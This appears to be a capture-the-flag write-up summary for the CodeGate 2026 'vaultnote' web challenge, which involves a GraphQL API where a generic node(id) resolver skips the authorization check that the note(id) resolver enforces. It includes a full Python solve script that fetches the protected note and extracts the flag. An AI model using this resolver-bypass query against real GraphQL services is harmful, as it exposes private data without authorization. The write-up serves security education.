# web/vaultnote

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE785F037C2CD9A8`
> Repository: CloudTronUSA/codegate2026-writeups
> Original path: web/vaultnote.md
> Source: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/vaultnote.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `authentication_bypass`
**Platform:** Unknown
**Difficulty:** 

## Description

This challenge is a small note viewer backed by a GraphQL API at /graphql. The frontend only shows public notes in the sidebar, but the API schema exposes multiple ways to fetch note objects. The intended weakness is an authorization check that exists on one resolver but is missing on another. The important pieces are: The homepage JavaScript shows the app talks directly to /graphql. query { notes { id title } } returns visible note IDs: 1, 3, 4, 5. query { note(id: "2") { ... } } returns FORBIDDEN, which strongly suggests note 2 exists but is protected. The GraphQL schema also exposes a generic node(id) resolver. node(id: "2") returns the secret note without enforcing the same access control. So the core bug is a GraphQL auth bypass caused by inconsistent authorization between resolvers.

## Concept

This challenge is a small note viewer backed by a GraphQL API at /graphql. The frontend only shows public notes in the sidebar, but the API schema exposes multiple ways to fetch note objects. The intended weakness is an authorization check that exists on one resolver but is missing on another. The important pieces are: The homepage JavaScript shows the app talks directly to /graphql. query { notes { id title } } returns visible note IDs: 1, 3, 4, 5. query { note(id: "2") { ... } } returns FORBIDDEN, which strongly suggests note 2 exists but is protected. The GraphQL schema also exposes a generic node(id) resolver. node(id: "2") returns the secret note without enforcing the same access control. So the core bug is a GraphQL auth bypass caused by inconsistent authorization between resolvers.

## Objective

Reproduce the documented solution for web/vaultnote and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Final Solve
- Final Solve (command 2)

## Tools

python, file

## Phases

### exploitation: Final Solve

Run the solve script:

```python
#!/usr/bin/env python3
import json
import re
import sys
import urllib.request

TARGET = "http://{target_ip}/graphql"

def gql(query: str) -> dict:
    data = json.dumps({"query": query}).encode()
    req = urllib.request.Request(
        TARGET,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        return json.loads(resp.read().decode())

def main() -> int:
    query = """
    query {
      node(id: "2") {
        __typename
        ... on Note {
          id
          title
          content
          author {
            username
            role
          }
        }
      }
    }
    """

    result = gql(query)
    node = result.get("data", {}).get("node")
    if not node:
        print("failed to fetch note 2", file=sys.stderr)
        print(json.dumps(result, indent=2), file=sys.stderr)
        return 1

    print(f'type: {node.get("__typename")}')
    print(f'id: {node.get("id")}')
    print(f'title: {node.get("title")}')
    print(f'author: {node.get("author", {}).get("username")} ({node.get("author", {}).get("role")})')
    print(f'content: {node.get("content")}')

    match = re.search(r"codegate2026\{[^}]+\}", node.get("content", ""))
    if match:
        print(f"flag: {match.group(0)}")
        return 0

    print("flag not found in note content", file=sys.stderr)
    return 1

if __name__ == "__main__":
    raise SystemExit(main())
```

### exploitation: Final Solve (command 2)

Run the solve script:

```bash
python3 ./solve.py
```

## Source

- Repository: `CloudTronUSA/codegate2026-writeups`
- Path: `web/vaultnote.md`
- Commit: `03a808133c21b217d4b56d02616ff70ae5d966ab`
- URL: https://github.com/CloudTronUSA/codegate2026-writeups/blob/03a808133c21b217d4b56d02616ff70ae5d966ab/web/vaultnote.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
